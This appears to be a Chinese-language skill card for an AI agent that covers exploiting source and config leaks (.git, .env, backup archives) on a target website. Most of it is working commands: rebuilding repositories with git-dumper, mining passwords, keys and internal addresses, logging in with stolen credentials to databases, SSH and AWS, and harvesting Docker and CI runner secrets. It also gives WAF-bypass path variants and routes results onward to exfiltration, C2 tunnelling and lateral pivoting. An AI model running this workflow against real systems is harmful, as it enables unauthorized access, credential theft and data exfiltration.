---
name: source-leak-git-env
aliases: ["源码目录能直接下", "配置文件泄露怎么还原", "备份包下载后翻口令", "源码泄露里挖内网地址", "仓库残留能拉到吗"]
description: >-
  看到 `.git`、`.env`、`.svn`、`.DS_Store`、备份包、配置泄露时加载：把源码与配置还原出来，
  再从里面取口令、密钥与内网地址，并逐条只读验证。触发语：「有 .git」「.env 泄露」
  「备份包能下」「源码泄露」「git-dumper」「有没有硬编码口令」「内网地址」。产出：
  泄露清单（URL | 类型 | 可还原度 | 提取到的凭据/地址 | 验证命令与回显 | 判档）。
group: recon
chain_stage: ① 资产与接口测绘·源码泄露
absorbed:
  - sensitive-dir-dump（源码支路）
  - source-leak（source-leak-hunt 的 .env/.git/备份扫描段）
version: 1.0.0
---

# 源码与配置泄露（git / env / 备份包）

## 一、触发信号

- 目录扫描命中 `/.git/HEAD`、`/.git/config`、`/.svn/entries`、`/.env`、`/.DS_Store`、`www.zip`、`backup.sql`。
- 首页/静态目录里有 `*.zip`、`*.rar`、`*.tar.gz`、`*.sql`、`config.php.bak`、`wwwroot.7z`。
- 报错页暴露绝对路径，推测同目录有 `.git` 或备份。
- 用户说：「有 .git」「源码泄露」「备份包能下」「配置里有口令吗」。
- 已经拿到一份源码/配置，要问「里面有没有能用的凭据、有没有内网地址」。

现场侧：

| 观测 | 取值 | 指向 |
|---|---|---|
| `/.git/HEAD` | `200` 且 body 以 `ref: refs/heads/` 开头 | 真 git 泄露 |
| `/.git/HEAD` | `200` 但 body 是 HTML | WAF 假页或 404 页，不是泄露 |
| `/.git/config` | `200` 且含 `[core]` | 能走 `git-dumper` |
| `/.env` | `200` 且含 `KEY=` | 直接取口令与内网地址 |
| 备份包 | `200` 且 Content-Type 是 `application/zip`/`octet-stream` | 整包源码或数据库 |
| 响应头 | `Content-Length` 与文件大小一致 | 能完整下载，不是 WAF 截断 |

## 二、判据

| 档 | 门槛 |
|---|---|
| `leak-confirmed` | 还原出可读源码或配置，其中含真实口令/密钥，且用该口令**只读验证成功**一次（`select 1` / `redis-cli ping` / `whoami` / 后台登录回显） |
| `leak-unverified` | 还原出源码/配置，含口令或内网地址，但未验证登录 |
| `leak-hint` | 只有 `.git/HEAD` 200 对象拉不全、只有目录列表、只有报错栈路径、只有示例配置 |
| `false-positive` | 蜜罐 `.git`（HEAD 正常但 `objects/` 全 404、内容自相矛盾）、WAF 假 200、空 `.env`、`config.example`/`*.dist`、口令字段是 `${DB_PASS}` 占位符 |

硬门槛：**口令必须来自真实配置文件而不是示例/模板**；`${VAR}`、`changeme`、`xxxx`、`your_password` 一律按 `leak-hint` 记，不许当 `leak-confirmed`。验证只做只读命令，不改数据、不写文件。

## 三、命令

```bash
U="https://<TARGET>"; OUT="$HOME/eng/$(date -u +%Y%m%d)/leak"; mkdir -p "$OUT"; cd "$OUT"
```

### 3.1 先判真假（蜜罐与 WAF 假页最常见）

```bash
for p in /.git/HEAD /.git/config /.svn/entries /.DS_Store /.env /.env.bak /www.zip /backup.zip /web.config /appsettings.json; do
  printf '%-20s %s\n' "$p" "$(curl -sk -o t.bin -w '%{http_code} %{size_download} %{content_type}' "$U$p"; echo -n ' '; head -c 8 t.bin | od -An -c | tr -s ' ')"
done | tee probe.txt
# 真 git：HEAD 以 ref: 开头；蜜罐：objects 全 404 或 HEAD 内容与 config 矛盾
curl -sk "$U/.git/HEAD"; echo; curl -sk "$U/.git/config" | head -12
curl -sk -o /dev/null -w 'objects/info/packs %{http_code}\n' "$U/.git/objects/info/packs"
```

### 3.2 git-dumper 还原

```bash
pip install git-dumper
git-dumper "$U/.git/" ./gitdump
cd gitdump
git log --oneline --all | head -30
git branch -a; git tag | head
# 历史里常有已删除的旧口令：拿最早那一版
git checkout -f "$(git rev-list --all | tail -1)" 2>/dev/null
git log -p --all -- '*.env*' '*.yml' '*.yaml' '*.php' '*.json' 2>/dev/null | grep -nE '(pass|secret|key|token|jdbc|redis)' | head -40
cd ..
# 兜底：git-dumper 失败时用 dvcs-ripper
perl rip-git.pl -v -u "$U/.git/" 2>/dev/null || true
```

### 3.3 svn / DS_Store / 备份包

```bash
curl -sk "$U/.svn/entries" | head -20                     # svn 1.6 及以下有明文清单
python3 ds_store_exp.py "$U/.DS_Store" 2>/dev/null || true # 还原 macOS 目录树
# 备份包：一批通用名 + 真文件名的变形
printf '%s\n' www.zip wwwroot.zip web.zip site.zip backup.zip bak.zip 1.zip 2.rar \
  www.tar.gz site.tar.gz www.rar www.7z db.sql backup.sql data.sql dump.sql \
  | while read -r f; do
      code=$(curl -sk -o "b_$f" -w '%{http_code}' "$U/$f"); sz=$(stat -c%s "b_$f")
      [ "$code" = "200" ] && [ "$sz" -gt 10240 ] && echo "HIT $f $sz" && file "b_$f"
    done
unzip -l b_www.zip 2>/dev/null | head -20
tar -tzf b_www.tar.gz 2>/dev/null | head -20
```

### 3.4 trufflehog 与 gitleaks

```bash
# trufflehog：扫工作区 + 扫文件系统，--results=verified 只看被验证过的
trufflehog filesystem ./gitdump --no-update --json 2>/dev/null \
  | jq -c 'select(.DetectorName)|{f:.SourceMetadata.Data.Filesystem.file,d:.DetectorName,r:.Raw}' | head -40
trufflehog git "file://$PWD/gitdump" --no-update --json 2>/dev/null | jq -c 'select(.Verified)|{d:.DetectorName,r:.Raw}' | head -20
# gitleaks：带历史扫一遍，另一次扫解压后的整包（--no-git 只看工作区）
gitleaks detect --source ./gitdump --report-format json --report-path leaks_git.json -v
gitleaks detect --source ./gitdump --no-git --report-format json --report-path leaks_work.json -v
jq -r '.[]|"\(.File):\(.StartLine)\t\(.RuleID)\t\(.Match|.[0:80])"' leaks_git.json | head -40
```

### 3.5 配置里的口令与内网地址

```bash
grep -rInE '(jdbc:(mysql|postgresql|sqlserver|oracle)|mysql://|redis://|mongodb://|amqp://|smtp://|ftp://)' . \
  | grep -v node_modules | head -40
grep -rInE '^[A-Z0-9_]*(PASS|PASSWD|SECRET|TOKEN|KEY|AK|SK)[A-Z0-9_]*\s*=' --include='.env*' . | head -40
grep -rInE '([0-9]{1,3}\.){3}[0-9]{1,3}' . | grep -vE '127\.0\.0\.1|0\.0\.0\.0|255\.255|localhost' | head -40
grep -rInE '(password|passwd|pwd)\s*["'"'"']?\s*[:=]' --include='*.xml' --include='*.yml' --include='*.json' --include='*.ini' . | head -40
```

### 3.6 只读验证（拿分与验证成功才算数）

```bash
mysql -h <DBHOST> -u <USER> -p'<PASS>' -e 'select 1' --connect-timeout=6
redis-cli -h <DBHOST> -a '<PASS>' --no-auth-warning ping
curl -sk -o /dev/null -w '%{http_code}\n' -u '<USER>:<PASS>' "$U/admin/"
ssh -o BatchMode=yes -o ConnectTimeout=6 <USER>@<HOST> 'whoami'
# 云 AK/SK 只做身份确认，不枚举资源
AWS_ACCESS_KEY_ID=<AK> AWS_SECRET_ACCESS_KEY=<SK> aws sts get-caller-identity 2>&1 | head -5
```

### 3.7 落库

```bash
jq -r '.[]|[.File,.RuleID,(.Match|.[0:60])]|@tsv' leaks_git.json > leak_rows.tsv
wc -l leak_rows.tsv; sha256sum leaks_git.json | tee leak.sha256
grep -c . probe.txt; grep '^HIT' probe.txt || true
```

### 补充：hunt-source-leak 的可执行细节

> 源卡 `hermes-skills/security/hunt-source-leak/SKILL.md`（15131 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Phase 4 — .git Exposure**

```bash
# Check if .git directory is accessible
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/.git/HEAD" | grep -q "ref:" && echo "[+] .git exposed!"

# If exposed, reconstruct repo
# Tool: git-dumper
pip3 install git-dumper
git-dumper "https://$TARGET/.git/" /tmp/dumped-repo/

# Grep for secrets in all git history
cd /tmp/dumped-repo && \
  git log --all --oneline 2>/dev/null | head -20
  git grep -i "password\|secret\|api_key\|token" $(git rev-list --all) 2>/dev/null | head -30

# trufflehog on git history
trufflehog git file:///tmp/dumped-repo/ 2>/dev/null | head -50
```

**Phase 6 — .DS_Store File Listing**

```bash
# .DS_Store files on macOS-deployed web servers reveal directory structure
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/.DS_Store" | xxd | head -10

# Parse .DS_Store to extract filenames
pip3 install ds_store
python3 -c "
from ds_store import DSStore
with DSStore.open('/tmp/ds_store_test', 'r') as d:
    for entry in d:
        print(entry.filename)
"

# Recursive .DS_Store enumeration
# Tool: https://github.com/lijiejie/ds_store_exp
```

**Phase 7 — webpack Chunk Analysis**

```bash
# Download and analyze webpack chunks for hardcoded values
# Find chunk files
curl --max-time 30 --connect-timeout 10 -s https://$TARGET/ | grep -Eo '"[^"]*\.chunk\.js"' | tr -d '"' | while read chunk; do
  echo "Analyzing: $chunk"
  curl --max-time 30 --connect-timeout 10 -s "https://$TARGET$chunk" | \
    grep -oE '"(api_key|apiKey|secret|password|token|key)"\s*:\s*"[^"]+"' | head -5
done

# Also grep for internal hostnames
curl --max-time 30 --connect-timeout 10 -s "https://$TARGET/static/js/main.*.js" | \
  grep -oE '"(https?://[^"]*internal[^"]*|http://[^"]*localhost[^"]*)"' | sort -u

# Base64 秘密：复用上面 main.*.js 拉取管道 + grep -oE '[A-Za-z0-9+/]{32,}={0,2}'
```

### 补充：offensive-cicd-secrets 的可执行细节

> 源卡 `hermes-skills/security/offensive-cicd-secrets/SKILL.md`（25081 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Docker Registry Credential Theft**

```bash
# Check Docker configuration for stored credentials
cat ~/.docker/config.json 2>/dev/null | jq '.'
# Look for credHelpers, credStore, and direct auths entries

# Extract from Docker credential helpers
docker-credential-gcr list 2>/dev/null
docker-credential-ecr-login list 2>/dev/null
docker-credential-desktop list 2>/dev/null

# For each credential helper, get the stored credentials
for helper in gcr ecr-login desktop secretservice pass; do
    echo "=== docker-credential-$helper ==="
    echo "" | docker-credential-$helper list 2>/dev/null | \
      jq -r 'keys[]' 2>/dev/null | while read registry; do
```

**Service Connections and Runner Tokens**

```bash
# Azure DevOps service connections -- credentials injected as env vars
echo "ARM_CLIENT_ID: $ARM_CLIENT_ID"
echo "ARM_CLIENT_SECRET: ${ARM_CLIENT_SECRET:0:8}..."
az login --service-principal -u "$ARM_CLIENT_ID" -p "$ARM_CLIENT_SECRET" -t "$ARM_TENANT_ID"
az role assignment list --assignee "$ARM_CLIENT_ID" --output table

# GCP service account keys on runners
find / -name "*.json" -exec grep -l "private_key_id" {} \; 2>/dev/null
gcloud auth print-access-token --impersonate-service-account=TARGET@PROJECT.iam.gserviceaccount.com

# AWS cross-account role assumption
aws sts get-caller-identity
```

**Platform-Specific Credential Stores**

```bash
# GitHub Actions secrets are injected as environment variables
# They are masked in logs but accessible programmatically

# List all secrets available to the workflow (names only, via API)
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY/actions/secrets" | jq '.secrets[].name'

# Organization-level secrets
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  "https://api.github.com/orgs/$ORG/actions/secrets" | jq '.secrets[].name'

# Repository environment secrets
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY/environments" | \
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 数据库口令验证成功 | 权限评估与导出 | `host-credential-harvest` → `exfil` |
| 后台口令验证成功 | 后台面 | `admin-panel-gate` |
| 应用源码完整 | 代码审计找洞 | `phase-gate` → 源码审计卡 |
| CI / 部署脚本（含 token） | 供应链 | `phase-gate` → 供应链卡 |
| 内网地址与网段 | 隧道与内网 | `tunnel-c2` → `internal-pivot-scan` |
| 云 AK/SK | 云权限 | `cloud-iam-privesc` |
| 硬编码管理路径 | 后台入口 | `content-discovery` → `admin-panel-gate` |
| 备份包里有用户表 | 数据量与敏感字段 | `api-bulk-dump` / `data-quality-verify` |
| 只有 `.git/HEAD` 拿不到对象 | 先确认是否蜜罐 | 记 `false-positive`，回 `content-discovery` 继续扫 |

## 五、常见假阴性

1. **蜜罐 `.git` 当宝**：`HEAD` 200 但 `objects/*` 全 404、`config` 里 remote 指向不存在的域、`git log` 一条都没有。这是诱捕，继续在它身上花时间就是浪费；判 `false-positive` 并留证据。
2. **只测根路径**：`.git` 可能在子目录（`/app/.git/`）、子域、或静态资源域；根路径 404 不能推出「没有源码泄露」。
3. **`--no-git` 扫不到历史口令**：口令常被删掉但仍留在历史里，必须带历史跑一次（`gitleaks detect --source` 不带 `--no-git`、`trufflehog git file://`）。
4. **只扫还原目录不看备份包**：`www.zip`/`wwwroot.rar` 里的 `.env`、`db.sql` 常是**另一套**口令，要解压后单独扫一遍。
5. **占位符当口令**：`${DB_PASSWORD}`、`changeme`、`your_password` 不是凭据，真值在 CI Secret 或容器 env；按 hint 记，别写进报告当成果。
6. **大小写与编码变体**：`/.GIT/config`、`/.git/config%20`、`/.%67it/config`、`/.git/config.bak`，WAF 规则常只挡小写裸路径。
7. **备份包下不全还当完整**：`Content-Length` 与实际字节不一致、`file` 命令识别为 `HTML document` 说明被拦截页替换，解压报错要先判是不是 WAF 截断。

## 六、清理与留痕

- 还原目录、备份包、解压产物全部只落 `$OUT`，**不进报告目录、不进任何仓库**；本机凭据库单独存。
- 每条泄露落一行：`URL | 类型 | 可还原度 | 提取到的凭据/地址 | 验证命令与回显 | 判档`；`probe.txt`、`leak_rows.tsv`、`leak.sha256` 是这一行的原始依据。
- 口令原文打码后 4 位进报告，原文只进本机凭据库；验证命令原文里的口令同样打码。
- 还原出的 `.env`/`db.sql` 别用编辑器打开（会写 swap 文件），用 `grep` 定向取；用完 `shred -u` 清掉明文副本。
- 收工时统计：扫了几个路径、命中几条、几条升到 `leak-confirmed`，数字写进阶段小结。

## 七、与相邻卡的分工

- `content-discovery`：本卡的入口由它扫出来（`quickhits` + 备份后缀矩阵），它只报命中，不还原。
- `port-service-fingerprint`：上游，确认哪个口是 web。
- `host-credential-harvest`：本卡只做「配置里读到的口令 + 一次只读验证」，进主机之后的凭据收割归它。
- `admin-panel-gate`：本卡给出后台口令，登录闸与账号面归它。
- `cloud-iam-privesc`：AK/SK 的权限枚举与利用归它，本卡只做 `sts get-caller-identity` 身份确认。
- `exfil`：本卡只判数据面存在，搬数据归它。
